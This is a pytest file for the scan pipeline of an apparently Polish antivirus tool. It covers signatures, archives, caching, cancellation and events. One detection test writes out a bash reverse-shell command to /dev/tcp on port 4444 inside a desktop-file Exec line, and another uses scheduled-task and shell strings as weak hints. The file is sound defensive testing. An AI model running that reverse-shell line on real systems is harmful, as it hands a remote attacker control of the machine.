"""Tests for aegis.core.scanner (the pipeline)."""

from __future__ import annotations

import gzip
import hashlib
import io
import json
import math
import os
import shutil
import sys
import tarfile
import tempfile
import threading
import time
import zipfile

import pytest

from aegis.core.scanner import CancellationToken, ScanResult, Scanner
from aegis.core.signatures import SignatureDB
from aegis.intel.baseline import ensure_baseline
from aegis.models import (
    DetectionLayer,
    Indicator,
    IndicatorKind,
    Severity,
    SCORE_HEURISTIC_STRONG,
)

MARKER = b"AEGIS-SIM-MARKER"


@pytest.fixture()
def db(eicar_bytes):
    """A database that knows the EICAR hash and one byte pattern."""
    database = SignatureDB(None)
    database.add_many(
        [
            Indicator(
                kind=IndicatorKind.SHA256,
                value=hashlib.sha256(eicar_bytes).hexdigest(),
                name="Sim.Eicar.TestFile",
                severity=Severity.CRITICAL,
                source="builtin",
            ),
            Indicator(
                kind=IndicatorKind.PATTERN,
                value=Indicator.pattern_from_text(MARKER.decode()),
                name="Sim.Marker.Pattern",
                severity=Severity.HIGH,
                source="builtin",
            ),
        ]
    )
    yield database
    database.close()


@pytest.fixture()
def samples(tmp_path, eicar_bytes):
    """A small tree: one known-bad, one pattern hit, one benign."""
    root = tmp_path / "samples"
    (root / "sub").mkdir(parents=True)
    (root / "eicar.com").write_bytes(eicar_bytes)
    (root / "sub" / "marked.bin").write_bytes(b"\x00" * 64 + MARKER + b"\x00" * 64)
    (root / "sub" / "notatka.txt").write_text("Zwyczajna notatka.\n" * 20, encoding="utf-8")
    return root


@pytest.fixture()
def scanner(db, config, bus) -> Scanner:
    config.use_scan_cache = False
    return Scanner(db, config, bus)


def make_zip(items: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, payload in items.items():
            archive.writestr(name, payload)
    return buffer.getvalue()


def by_name(result: ScanResult) -> dict[str, "object"]:
    return {os.path.basename(v.path): v for v in result.verdicts}


# --------------------------------------------------------------------------
# single file
# --------------------------------------------------------------------------
def test_known_hash_is_critical(scanner: Scanner, samples, eicar_bytes) -> None:
    verdict = scanner.scan_file(samples / "eicar.com")
    assert verdict.severity is Severity.CRITICAL
    assert verdict.score == 100.0
    assert verdict.threat_name == "Sim.Eicar.TestFile"
    assert verdict.sha256 == hashlib.sha256(eicar_bytes).hexdigest()
    assert verdict.size == len(eicar_bytes)
    assert verdict.skipped is None and verdict.error is None
    assert verdict.duration_ms >= 0.0
    rules = {d.rule for d in verdict.detections}
    assert "hash_match" in rules, "sygnatura hash musi trafić"
    assert "eicar" in rules, "heurystyka też powinna się wypowiedzieć"


def test_byte_pattern_match(scanner: Scanner, samples) -> None:
    verdict = scanner.scan_file(samples / "sub" / "marked.bin")
    assert verdict.is_threat
    assert verdict.severity is Severity.HIGH
    detection = next(d for d in verdict.detections if d.rule == "pattern_match")
    assert detection.threat_name == "Sim.Marker.Pattern"
    assert detection.indicator is not None
    assert "64" in detection.detail, "offset trafienia musi być w opisie"


@pytest.mark.parametrize(
    "name, runs",
    [("skrypt.sh", True), ("Faktura.desktop", True), ("aktualizacja.service", True),
     ("notatki.md", False), ("reguly.py", False)],
)
def test_a_starter_or_a_service_is_a_command_like_any_script(
    scanner: Scanner, db, tmp_path, name, runs
) -> None:
    """Notes and source code, on the other hand, may be about such a command.  Those of every
    antivirus are, and ours is no exception."""
    ensure_baseline(db)
    (tmp_path / name).write_text("Exec=bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'\n")
    found = [d.threat_name for d in scanner.scan_file(tmp_path / name).detections if d.rule == "pattern_match"]
    assert found == (["Generic.Script.ReverseShell"] if runs else [])


def test_benign_file_is_clean(scanner: Scanner, samples) -> None:
    verdict = scanner.scan_file(samples / "sub" / "notatka.txt")
    assert verdict.severity is Severity.CLEAN
    assert verdict.score == 0.0
    assert verdict.detections == []
    assert verdict.is_threat is False


def test_an_empty_file_is_clean_whatever_a_list_says(scanner: Scanner, db, tmp_path) -> None:
    """One careless row, and every __init__.py would end up in quarantine."""
    for name in ("sha256", "sha1", "md5"):
        db.add(Indicator(kind=IndicatorKind(name), value=hashlib.new(name).hexdigest(), source="x"))
    (tmp_path / "__init__.py").touch()
    assert scanner.scan_file(tmp_path / "__init__.py").severity is Severity.CLEAN
    assert scanner.scan_bytes(b"").severity is Severity.CLEAN


def test_scan_bytes(scanner: Scanner, eicar_bytes) -> None:
    verdict = scanner.scan_bytes(eicar_bytes, "probka-w-pamieci")
    assert verdict.path == "probka-w-pamieci"
    assert verdict.severity is Severity.CRITICAL
    assert scanner.scan_bytes(b"nic ciekawego").severity is Severity.CLEAN


def test_explicit_data_overrides_the_file(scanner: Scanner, samples, eicar_bytes) -> None:
    verdict = scanner.scan_file(samples / "sub" / "notatka.txt", data=eicar_bytes)
    assert verdict.severity is Severity.CRITICAL


def test_missing_file_becomes_an_error_verdict(scanner: Scanner, tmp_path) -> None:
    verdict = scanner.scan_file(tmp_path / "nie-ma.exe")
    assert verdict.error
    assert verdict.skipped
    assert verdict.severity is Severity.CLEAN


# --------------------------------------------------------------------------
# skip rules
# --------------------------------------------------------------------------
def test_oversized_file_is_skipped(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    scanner.config.max_file_size = 16
    target = tmp_path / "duzy.bin"
    target.write_bytes(eicar_bytes)
    verdict = scanner.scan_file(target)
    assert verdict.skipped
    assert "duży" in verdict.skipped
    assert verdict.detections == []


def test_internal_paths_are_skipped(scanner: Scanner, config, eicar_bytes) -> None:
    """Without this the scanner finds the samples in its own quarantine, forever."""
    internal = config.quarantine_dir / "sample.bin"
    internal.write_bytes(eicar_bytes)
    assert scanner.scan_file(internal).skipped


def test_excluded_directory_is_not_walked(scanner: Scanner, samples, eicar_bytes) -> None:
    scanner.config.excluded_names = ["__pycache__"]
    cache = samples / "__pycache__"
    cache.mkdir()
    (cache / "x.pyc").write_bytes(eicar_bytes)
    paths = {os.path.basename(v.path) for v in scanner.scan_paths([samples]).verdicts}
    assert "x.pyc" not in paths


@pytest.mark.parametrize(
    "folder", ["node_modules/left-pad", "venv/bin", ".git/hooks", "__pycache__", ".cache",
               ".venv/lib/python3.12/site-packages/zly"],
)
def test_no_folder_is_left_out_for_what_it_is_called(
    scanner: Scanner, tmp_path, eicar_bytes, folder
) -> None:
    """Anybody can call one "venv", and packages are a usual way in.  Four viruses in a
    project, and "Obiekty czyste"."""
    place = tmp_path / "projekt" / folder
    place.mkdir(parents=True)
    (place / "setup.exe").write_bytes(eicar_bytes)
    for start in (tmp_path / "projekt", tmp_path / "projekt" / folder.split("/")[0], place):
        assert [v.path for v in scanner.scan_paths([start]).threats] == [str(place / "setup.exe")]


def test_what_the_settings_leave_out_is_named(scanner: Scanner, samples, monkeypatch) -> None:
    """One mention for each folder, however many other things are left out as well."""
    monkeypatch.setattr("aegis.core.scanner._KEEP_SKIPPED", 0)
    scanner.config.excluded_names = ["node_modules"]
    scanner.config.excluded_paths = [str(samples / "archiwum")]
    folders = [samples / "sub" / "node_modules", samples / "node_modules", samples / "archiwum"]
    for folder in folders:
        (folder / "node_modules").mkdir(parents=True)
        (folder / "a.js").write_text("1")
    result = scanner.scan_paths([samples], keep_clean=False)
    assert sorted(v.path for v in result.left_out) == sorted(map(str, folders))
    assert not any(v.was_checked or v.is_threat for v in result.left_out)
    assert (result.stats.files_scanned, result.stats.files_skipped) == (3, 3)
    assert scanner.scan_paths([samples / "sub"], recursive=False).left_out == []


def test_excluded_paths_from_config(scanner: Scanner, samples) -> None:
    scanner.config.excluded_paths = [str(samples / "sub")]
    names = {os.path.basename(v.path) for v in scanner.scan_paths([samples]).verdicts}
    assert "marked.bin" not in names
    assert "eicar.com" in names


def test_symlinks_are_skipped_by_default(scanner: Scanner, samples) -> None:
    link = samples / "link.com"
    link.symlink_to(samples / "eicar.com")
    verdict = scanner.scan_file(link)
    assert verdict.skipped == "link symboliczny"
    assert not verdict.is_threat


def test_symlinks_are_followed_when_configured(scanner: Scanner, samples) -> None:
    scanner.config.follow_symlinks = True
    link = samples / "link.com"
    link.symlink_to(samples / "eicar.com")
    assert scanner.scan_file(link).severity is Severity.CRITICAL


def test_directories_and_devices_are_not_files(scanner: Scanner, samples) -> None:
    assert scanner.scan_file(samples / "sub").skipped


# --------------------------------------------------------------------------
# archives
# --------------------------------------------------------------------------
def test_archive_member_is_found_and_attributed_to_the_container(
    scanner: Scanner, tmp_path, eicar_bytes
) -> None:
    target = tmp_path / "paczka.zip"
    target.write_bytes(make_zip({"czyste.txt": b"nic", "kat/eicar.com": eicar_bytes}))
    verdict = scanner.scan_file(target)
    assert verdict.severity is Severity.CRITICAL
    assert verdict.path == str(target)
    detection = next(d for d in verdict.detections if d.rule == "hash_match")
    assert detection.path == str(target), "wykrycie dotyczy pliku na dysku"
    assert "kat/eicar.com" in detection.detail, "nazwa wpisu musi być w opisie"


def test_nested_archives_up_to_the_depth_limit(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    level1 = make_zip({"eicar.com": eicar_bytes})
    level2 = make_zip({"level1.zip": level1})
    target = tmp_path / "nested.zip"
    target.write_bytes(level2)

    scanner.config.archive_max_depth = 2
    assert scanner.scan_file(target).severity is Severity.CRITICAL

    scanner.config.archive_max_depth = 1
    assert scanner.scan_file(target).severity is Severity.CLEAN

    scanner.config.archive_max_depth = 0
    assert scanner.scan_file(target).severity is Severity.CLEAN


def test_archives_can_be_switched_off(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    target = tmp_path / "p.zip"
    target.write_bytes(make_zip({"eicar.com": eicar_bytes}))
    scanner.config.scan_archives = False
    assert scanner.scan_file(target).severity is Severity.CLEAN


def test_member_budget_is_enforced(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    items = {f"pad{n:03d}.txt": b"wypelniacz" for n in range(40)}
    items["zzz-eicar.com"] = eicar_bytes
    target = tmp_path / "wiele.zip"
    target.write_bytes(make_zip(items))

    scanner.config.archive_max_members = 5
    assert scanner.scan_file(target).severity is Severity.CLEAN
    scanner.config.archive_max_members = 500
    assert scanner.scan_file(target).severity is Severity.CRITICAL


def test_uncompressed_budget_is_enforced(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    target = tmp_path / "budget.zip"
    target.write_bytes(make_zip({"aaa.bin": b"\x00" * 100000, "zzz-eicar.com": eicar_bytes}))
    scanner.config.archive_max_uncompressed = 1000
    verdict = scanner.scan_file(target)
    assert not any(d.rule == "hash_match" for d in verdict.detections)


def test_broken_archive_does_not_raise(scanner: Scanner, tmp_path) -> None:
    target = tmp_path / "zepsute.zip"
    target.write_bytes(b"PK\x03\x04" + os.urandom(500))
    verdict = scanner.scan_file(target)
    assert verdict.error is None


def test_encrypted_member_is_skipped_quietly(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("eicar.com", eicar_bytes)
    raw = bytearray(buffer.getvalue())
    raw[6] |= 0x01  # claim "encrypted" in the local header's general purpose flags
    target = tmp_path / "zaszyfrowane.zip"
    target.write_bytes(bytes(raw))
    verdict = scanner.scan_file(target)
    assert verdict.error is None


# --------------------------------------------------------------------------
# jobs
# --------------------------------------------------------------------------
def test_iter_scan_is_a_generator_and_covers_the_tree(scanner: Scanner, samples) -> None:
    import types

    stream = scanner.iter_scan([samples])
    assert isinstance(stream, types.GeneratorType)
    names = {os.path.basename(v.path) for v in stream}
    assert names == {"eicar.com", "marked.bin", "notatka.txt"}


def test_non_recursive_scan_stays_at_the_top_level(scanner: Scanner, samples) -> None:
    names = {os.path.basename(v.path) for v in scanner.iter_scan([samples], recursive=False)}
    assert names == {"eicar.com"}


def test_scan_paths_stats_and_threats(scanner: Scanner, samples) -> None:
    result = scanner.scan_paths([samples])
    assert isinstance(result, ScanResult)
    assert result.cancelled is False
    assert result.stats.files_scanned == 3
    assert result.stats.threats_found == 2
    assert result.stats.errors == 0
    assert result.stats.bytes_scanned > 0
    assert result.stats.finished_at is not None
    assert result.stats.duration >= 0.0
    assert {os.path.basename(v.path) for v in result.threats} == {"eicar.com", "marked.bin"}


def test_scan_paths_accepts_a_bare_path(scanner: Scanner, samples) -> None:
    assert scanner.scan_paths(samples / "eicar.com").stats.files_scanned == 1
    assert scanner.scan_paths(str(samples)).stats.files_scanned == 3


def test_skipped_files_are_counted_separately(scanner: Scanner, samples) -> None:
    (samples / "link.com").symlink_to(samples / "eicar.com")
    result = scanner.scan_paths([samples])
    assert result.stats.files_scanned == 3
    assert result.stats.files_skipped == 1


@pytest.mark.parametrize("threads", [1, 2, 4])
def test_thread_count_does_not_change_the_outcome(db, config, bus, samples, threads) -> None:
    config.use_scan_cache = False
    config.scan_threads = threads
    result = Scanner(db, config, bus).scan_paths([samples])
    assert result.stats.files_scanned == 3
    assert len(result.threats) == 2


def test_many_files_are_all_scanned(db, config, tmp_path, eicar_bytes) -> None:
    config.use_scan_cache = False
    config.scan_threads = 4
    root = tmp_path / "duzo"
    root.mkdir()
    for index in range(120):
        (root / f"f{index:03d}.bin").write_bytes(eicar_bytes if index % 10 == 0 else b"czysty")
    result = Scanner(db, config).scan_paths([root])
    assert result.stats.files_scanned == 120
    assert len(result.threats) == 12


# --------------------------------------------------------------------------
# cancellation
# --------------------------------------------------------------------------
def test_cancellation_token_basics() -> None:
    token = CancellationToken()
    assert token.cancelled is False
    token.cancel()
    assert token.cancelled is True
    token.reset()
    assert token.cancelled is False


def test_cancelled_before_start(scanner: Scanner, samples) -> None:
    token = CancellationToken()
    token.cancel()
    result = scanner.scan_paths([samples], token=token)
    assert result.cancelled is True
    assert result.verdicts == []
    assert result.stats.files_scanned == 0


def test_cancellation_mid_stream_stops_promptly(db, config, tmp_path, eicar_bytes) -> None:
    config.use_scan_cache = False
    config.scan_threads = 1
    root = tmp_path / "wiele"
    root.mkdir()
    for index in range(400):
        (root / f"f{index:04d}.bin").write_bytes(eicar_bytes)
    scanner = Scanner(db, config)
    token = CancellationToken()
    seen = 0
    for _ in scanner.iter_scan([root], token=token):
        seen += 1
        if seen == 5:
            token.cancel()
    assert 5 <= seen < 400, f"skan nie zatrzymał się szybko (przeskanowano {seen})"


def test_cancellation_stops_between_archive_members(db, config, tmp_path, eicar_bytes) -> None:
    """A zip with thousands of members must not run to the end after a cancel."""
    config.use_scan_cache = False
    config.scan_threads = 1
    config.archive_max_members = 20000
    items = {f"m{n:05d}.txt": b"wypelniacz %d" % n for n in range(4000)}
    items["zzz-eicar.com"] = eicar_bytes
    target = tmp_path / "ogromne.zip"
    target.write_bytes(make_zip(items))

    token = CancellationToken()
    token.cancel()
    scanner = Scanner(db, config)
    started = time.monotonic()
    verdict = scanner._scan_one(target, token=token)
    assert time.monotonic() - started < 2.0
    assert verdict.severity is Severity.CLEAN, "rekurencja nie zatrzymała się na tokenie"


def test_cancellation_is_reported_on_the_bus(scanner: Scanner, samples, bus) -> None:
    token = CancellationToken()
    token.cancel()
    scanner.scan_paths([samples], token=token)
    types = [event.type.value for event in bus.history()]
    assert "scan_cancelled" in types
    assert "scan_finished" not in types


# --------------------------------------------------------------------------
# events
# --------------------------------------------------------------------------
def test_scan_lifecycle_events(scanner: Scanner, samples, bus) -> None:
    scanner.scan_paths([samples])
    counts = bus.counts()
    assert counts.get("scan_started") == 1
    assert counts.get("scan_finished") == 1
    assert counts.get("scan_file_done") == 3
    assert counts.get("threat_found") == 2
    threat = next(e for e in bus.history() if e.type.value == "threat_found")
    assert threat.payload["threat_name"]
    assert threat.payload["severity"] in {"high", "critical"}
    assert "verdict" in threat.payload
    finished = next(e for e in bus.history() if e.type.value == "scan_finished")
    assert finished.payload["files_scanned"] == 3


@pytest.mark.parametrize("count, said", [(1, "1 plik, "), (3, "3 pliki, "), (5, "5 plików, ")])
def test_the_log_counts_the_files_in_correct_polish(scanner, bus, tmp_path, count, said) -> None:
    folder = tmp_path / "folder"
    folder.mkdir()
    for number in range(count):
        (folder / f"{number}.txt").write_text("notatka", encoding="utf-8")
    scanner.scan_paths([folder])
    assert f"Skanowanie zakończone: {said}" in bus.history()[-1].message


def test_a_clean_file_has_hints_but_no_threat_name(scanner: Scanner, bus, tmp_path) -> None:
    tool = tmp_path / "narzedzie.sh"
    tool.write_text("#!/bin/sh\ncrontab -l > kopia\n", encoding="utf-8")
    verdict = scanner.scan_file(tool)
    assert verdict.detections and not verdict.is_threat
    assert verdict.threat_name == "" == verdict.to_dict()["threat_name"]
    told = bus.history()[-1].payload
    assert told["threat_name"] == "" and [hint["rule"] for hint in told["hints"]] == [
        detection.rule for detection in verdict.detections
    ]


def test_progress_events_are_throttled(db, config, tmp_path) -> None:
    """A 20k-file scan must not push 20k progress events into the GUI queue."""
    from aegis.events import EventBus

    config.use_scan_cache = False
    config.scan_threads = 2
    root = tmp_path / "duzo"
    root.mkdir()
    for index in range(600):
        (root / f"f{index:04d}.txt").write_bytes(b"tresc %d" % index)
    bus = EventBus(history=4000)
    scanner = Scanner(db, config, bus)
    started = time.monotonic()
    result = scanner.scan_paths([root])
    elapsed = time.monotonic() - started
    progress = bus.counts().get("scan_progress", 0)
    assert result.stats.files_scanned == 600
    assert progress <= 2 + math.ceil(elapsed * 21), f"{progress} zdarzeń w {elapsed:.2f}s"


def test_scanner_without_a_bus(db, config, samples) -> None:
    config.use_scan_cache = False
    assert Scanner(db, config).scan_paths([samples]).stats.files_scanned == 3


# --------------------------------------------------------------------------
# result cache
# --------------------------------------------------------------------------
def test_cache_hit_on_second_scan(db, config, bus, samples) -> None:
    config.use_scan_cache = True
    scanner = Scanner(db, config, bus)
    first = scanner.scan_paths([samples])
    assert config.cache_path.is_file()
    assert not any(e.payload.get("cached") for e in bus.history() if e.type.value == "scan_file_done")

    bus.clear_history()
    second = scanner.scan_paths([samples])
    cached = [e for e in bus.history() if e.type.value == "scan_file_done" and e.payload["cached"]]
    assert len(cached) == 3
    # iter_scan yields in completion order, so compare by path, never by index.
    assert {v.path: v.score for v in second.threats} == {v.path: v.score for v in first.threats}
    assert {v.path: v.threat_name for v in second.threats} == {
        v.path: v.threat_name for v in first.threats
    }


def test_cache_is_invalidated_by_modification(db, config, samples) -> None:
    config.use_scan_cache = True
    scanner = Scanner(db, config)
    assert scanner.scan_file(samples / "sub" / "notatka.txt").severity is Severity.CLEAN
    (samples / "sub" / "notatka.txt").write_bytes(MARKER * 3)
    os.utime(samples / "sub" / "notatka.txt", (1000, 1000))
    assert scanner.scan_file(samples / "sub" / "notatka.txt").is_threat


def test_cache_is_invalidated_by_a_database_update(db, config, samples) -> None:
    """A fresh signature feed must not be ignored because of yesterday's cache."""
    config.use_scan_cache = True
    marked = samples / "sub" / "czysty.bin"
    marked.write_bytes(b"\x00" * 10 + b"NOWY-WZORZEC" + b"\x00" * 10)

    scanner = Scanner(db, config)
    assert scanner.scan_file(marked).severity is Severity.CLEAN

    db.add(
        Indicator(
            kind=IndicatorKind.PATTERN,
            value=Indicator.pattern_from_text("NOWY-WZORZEC"),
            name="Sim.Nowy.Wzorzec",
        )
    )
    fresh = Scanner(db, config)      # re-reads the cache file
    assert fresh.scan_file(marked).is_threat


def test_cache_can_be_disabled_and_cleared(db, config, samples) -> None:
    config.use_scan_cache = True
    scanner = Scanner(db, config)
    scanner.scan_paths([samples])
    assert config.cache_path.is_file()
    scanner.clear_cache()
    assert not config.cache_path.exists()

    config.use_scan_cache = False
    other = Scanner(db, config)
    other.scan_paths([samples])
    assert not config.cache_path.exists()


def _infected_zip(path, eicar_bytes) -> None:
    items = {f"m{n:03d}.txt": b"wypelniacz" for n in range(30)}
    items["zzz.com"] = eicar_bytes
    path.write_bytes(make_zip(items))


def test_interrupted_analysis_is_never_remembered(db, config, tmp_path, eicar_bytes) -> None:
    """Pressing Stop used to file the unread archive as clean, for good."""
    config.use_scan_cache = True
    target = tmp_path / "paczka.zip"
    _infected_zip(target, eicar_bytes)
    scanner = Scanner(db, config)
    token = CancellationToken()
    token.cancel()
    verdict = scanner._scan_one(target, token=token)
    assert not verdict.is_threat
    assert verdict.incomplete, "przerwana analiza nie może udawać pełnej"
    assert scanner.scan_file(target).severity is Severity.CRITICAL


NEW_SIGNATURE = Indicator(
    kind=IndicatorKind.PATTERN, value=Indicator.pattern_from_text("NOWY-WZORZEC"), name="Sim.Nowy"
)


def test_running_scanner_honours_a_database_update(db, config, tmp_path) -> None:
    """The window keeps one scanner for hours; downloading signatures must work there."""
    config.use_scan_cache = True
    target = tmp_path / "plik.bin"
    target.write_bytes(b"..NOWY-WZORZEC..")
    scanner = Scanner(db, config)
    assert not scanner.scan_file(target).is_threat
    db.add(NEW_SIGNATURE)
    assert scanner.scan_file(target).is_threat


def test_old_verdicts_are_not_saved_under_a_new_database_version(db, config, tmp_path) -> None:
    config.use_scan_cache = True
    target, other = tmp_path / "plik.bin", tmp_path / "inny.txt"
    target.write_bytes(b"..NOWY-WZORZEC..")
    other.write_text("cokolwiek")
    scanner = Scanner(db, config)
    scanner.scan_paths([target])
    db.add(NEW_SIGNATURE)
    scanner.scan_paths([other])                       # writes the cache file again
    assert Scanner(db, config).scan_file(target).is_threat


def test_verdict_made_during_an_update_is_not_stored(db, config, tmp_path, monkeypatch) -> None:
    config.use_scan_cache = True
    target = tmp_path / "plik.bin"
    target.write_bytes(b"..NOWY-WZORZEC..")
    scanner = Scanner(db, config)
    genuine = scanner._analyse

    def update_lands_meanwhile(verdict, **kwargs):
        genuine(verdict, **kwargs)
        db.add(NEW_SIGNATURE)

    monkeypatch.setattr(scanner, "_analyse", update_lands_meanwhile)
    assert not scanner.scan_file(target).is_threat
    monkeypatch.undo()
    assert scanner.scan_file(target).is_threat


def test_cache_depends_on_the_scan_settings(db, config, tmp_path, eicar_bytes) -> None:
    config.use_scan_cache = True
    target = tmp_path / "paczka.zip"
    _infected_zip(target, eicar_bytes)
    config.scan_archives = False
    scanner = Scanner(db, config)
    assert not scanner.scan_file(target).is_threat
    config.scan_archives = True
    assert scanner.scan_file(target).is_threat


@pytest.mark.skipif(os.name == "nt", reason="ctime oznacza tam datę utworzenia")
def test_resetting_the_modification_time_does_not_fool_the_cache(
    db, config, tmp_path, eicar_bytes
) -> None:
    config.use_scan_cache = True
    target = tmp_path / "program.exe"
    target.write_bytes(b"A" * len(eicar_bytes))
    scanner = Scanner(db, config)
    assert not scanner.scan_file(target).is_threat
    before = target.stat()
    time.sleep(0.02)
    with open(target, "r+b") as fh:
        fh.write(eicar_bytes)
    os.utime(target, ns=(before.st_atime_ns, before.st_mtime_ns))
    after = target.stat()
    assert (after.st_size, after.st_mtime_ns, after.st_ino) == (
        before.st_size, before.st_mtime_ns, before.st_ino
    )
    assert scanner.scan_file(target).is_threat


def test_where_changes_leave_no_trace_nothing_is_taken_for_granted(
    db, config, tmp_path, eicar_bytes, monkeypatch
) -> None:
    """On a USB stick ``ctime`` is the date of the file, and any program can put that back."""
    class OnAStick:
        def __init__(self, info):
            self._info = info

        def __getattr__(self, name):
            if name in ("st_mtime_ns", "st_ctime_ns"):         # to two seconds, both of them
                return self._info.st_mtime_ns // 2_000_000_000 * 2_000_000_000
            return getattr(self._info, name)

    real = os.stat
    monkeypatch.setattr(os, "stat", lambda *args, **how: OnAStick(real(*args, **how)))
    config.use_scan_cache = True
    target = tmp_path / "program.exe"
    target.write_bytes(b"A" * len(eicar_bytes))
    before = real(target)
    scanner = Scanner(db, config)
    assert not scanner.scan_file(target).is_threat
    target.write_bytes(eicar_bytes)
    os.utime(target, ns=(before.st_atime_ns, before.st_mtime_ns))
    assert scanner.scan_file(target).is_threat


def test_cache_does_not_grow_without_limit(db, config, tmp_path, monkeypatch) -> None:
    """Realtime protection adds an entry per file for as long as it runs."""
    from aegis.core import scanner as module

    monkeypatch.setattr(module, "CACHE_MAX_ENTRIES", 10)
    config.use_scan_cache = True
    scanner = Scanner(db, config)
    for index in range(40):
        (tmp_path / f"{index}.txt").write_text(str(index))
        scanner.scan_file(tmp_path / f"{index}.txt")
    assert len(scanner._cache) == 10
    assert str(tmp_path / "39.txt") in scanner._cache


def test_unreadable_cache_file_is_ignored(db, config, samples) -> None:
    config.use_scan_cache = True
    config.cache_path.write_text("{to nie jest json", encoding="utf-8")
    assert Scanner(db, config).scan_paths([samples]).stats.files_scanned == 3


@pytest.mark.skipif(sys.platform in ("win32", "darwin"), reason="nazwy są tam zawsze w Unicode")
def test_a_name_that_is_not_utf8_does_not_cost_the_scan_its_result(
    db, config, bus, samples
) -> None:
    """One photo from an old disk was enough for every scan to end with nothing."""
    config.use_scan_cache = True
    photo = os.fsencode(samples) + "/zdjęcie.jpg".encode("iso-8859-2")
    with open(photo, "wb") as fh:
        fh.write(b"wakacje")
    for remembered in (False, True):
        bus.clear_history()
        result = Scanner(db, config, bus).scan_paths([samples])
        assert len(result.threats) == 2 and result.stats.files_scanned == 4
        seen = {e.payload["path"]: e.payload["cached"] for e in bus.history()
                if e.type.value == "scan_file_done"}
        assert seen[os.fsdecode(photo)] is remembered, "ta sama nazwa, co do bajtu"


@pytest.mark.parametrize(
    "trouble", [OSError(28, "brak miejsca"), ValueError("nie da się zapisać"), RecursionError()],
    ids=["dysk", "wartość", "co-innego"],
)
def test_a_cache_that_cannot_be_saved_does_not_cost_the_scan_its_result(
    db, config, samples, monkeypatch, trouble
) -> None:
    from aegis.core import scanner as module

    config.use_scan_cache = True

    def refuse(*_args, **_kwargs):
        raise trouble

    monkeypatch.setattr(module.json, "dumps", refuse)
    scanner = Scanner(db, config)
    for _ in range(2):
        assert len(scanner.scan_paths([samples]).threats) == 2


@pytest.mark.parametrize("entry", [None, "tekst", [], {}, {"file": None}, {"verdict": 5}])
def test_nonsense_in_the_cache_file_is_ignored(db, config, samples, entry) -> None:
    config.use_scan_cache = True
    Scanner(db, config).scan_paths([samples])
    saved = json.loads(config.cache_path.read_text())
    assert len(saved["entries"]) == 3
    for path, record in saved["entries"].items():
        saved["entries"][path] = {**record, **entry} if isinstance(entry, dict) and entry else entry
    config.cache_path.write_text(json.dumps(saved))
    result = Scanner(db, config).scan_paths([samples])
    assert (result.stats.files_scanned, result.stats.errors) == (3, 0)
    assert len(result.threats) == 2


# --------------------------------------------------------------------------
# robustness
# --------------------------------------------------------------------------
def test_an_exploding_heuristic_does_not_abort_the_scan(scanner: Scanner, samples, monkeypatch) -> None:
    from aegis.core import scanner as module

    def explode(*_args, **_kwargs):
        raise RuntimeError("boom")

    monkeypatch.setattr(module.heuristics, "analyze", explode)
    result = scanner.scan_paths([samples])
    assert len(result.verdicts) == 3
    assert result.stats.errors == 3
    assert all("Błąd wewnętrzny" in (v.error or "") for v in result.verdicts)


def test_file_vanishing_mid_scan_is_an_error_not_a_crash(scanner: Scanner, tmp_path) -> None:
    target = tmp_path / "ulotny.bin"
    target.write_bytes(b"x" * 100)
    original = Scanner._read_and_hash

    def vanish(self, path, stat_result):
        os.unlink(path)
        return original(self, path, stat_result)

    Scanner._read_and_hash = vanish
    try:
        verdict = scanner.scan_file(target)
    finally:
        Scanner._read_and_hash = original
    assert verdict.error and verdict.skipped


@pytest.mark.parametrize("shift", [-40, -3, 0, 500])
def test_big_file_is_examined_to_the_end(db, config, tmp_path, eicar_bytes, monkeypatch, shift) -> None:
    """Padding a file used to be enough to push a threat out of sight."""
    from aegis.core import scanner as scanner_module
    from aegis.core import signatures as signatures_module

    monkeypatch.setattr(scanner_module, "ANALYSIS_LIMIT", 1000)
    monkeypatch.setattr(signatures_module, "_STREAM_WINDOW", 1000)
    db.add(Indicator(IndicatorKind.PATTERN, eicar_bytes.hex(), "Wzorzec.Eicar"))
    target = tmp_path / "duzy.bin"
    # Around the edge of a window as well, where half a match is in each.
    target.write_bytes(b"\x00" * (3000 + shift) + eicar_bytes + b"\x00" * 2500)
    verdict = Scanner(db, config).scan_file(target)
    assert verdict.size == target.stat().st_size
    assert [d.rule for d in verdict.detections if d.layer is DetectionLayer.SIGNATURE] == ["pattern_match"]
    assert f"pozycji {3000 + shift} " in verdict.detections[0].detail


def test_big_archive_is_opened_from_disk(db, config, tmp_path, eicar_bytes, monkeypatch) -> None:
    from aegis.core import scanner as module

    monkeypatch.setattr(module, "ANALYSIS_LIMIT", 1000)
    target = tmp_path / "duzy.zip"
    target.write_bytes(make_zip({"szum.bin": os.urandom(5000), "eicar.com": eicar_bytes}))
    assert Scanner(db, config).scan_file(target).severity is Severity.CRITICAL


def test_weak_hints_in_different_members_do_not_add_up(scanner, tmp_path) -> None:
    """Forty source files with one odd string each are a code archive, not malware."""
    member = b"import os\nos.system('chmod +x a')\n# wscript.shell schtasks /create\n" * 3
    single, many = tmp_path / "jeden.zip", tmp_path / "wiele.zip"
    single.write_bytes(make_zip({"a.py": member}))
    many.write_bytes(make_zip({f"m{n}.py": member for n in range(60)}))
    assert scanner.scan_file(single).score > 0
    assert scanner.scan_file(many).score == scanner.scan_file(single).score


def test_followed_link_to_a_parent_directory_is_walked_once(scanner, tmp_path) -> None:
    root = tmp_path / "petla"
    root.mkdir()
    (root / "plik.txt").write_text("x")
    (root / "w-gore").symlink_to(root)
    (root / "jeszcze-raz").symlink_to(root)
    scanner.config.follow_symlinks = True
    assert scanner.scan_paths([root]).stats.files_scanned == 1


def test_incomplete_files_are_counted(scanner, tmp_path, eicar_bytes) -> None:
    (tmp_path / "x").mkdir()
    (tmp_path / "x" / "a.zip").write_bytes(make_zip({f"{n}": b"a" for n in range(9)}))
    scanner.config.archive_max_members = 3
    stats = scanner.scan_paths([tmp_path / "x"]).stats
    assert (stats.files_scanned, stats.files_incomplete) == (1, 1)


def test_unread_file_is_not_the_same_as_a_clean_one(scanner, tmp_path) -> None:
    verdict = scanner.scan_file(tmp_path / "nie-ma-takiego")
    assert verdict.severity is Severity.CLEAN and verdict.was_checked is False


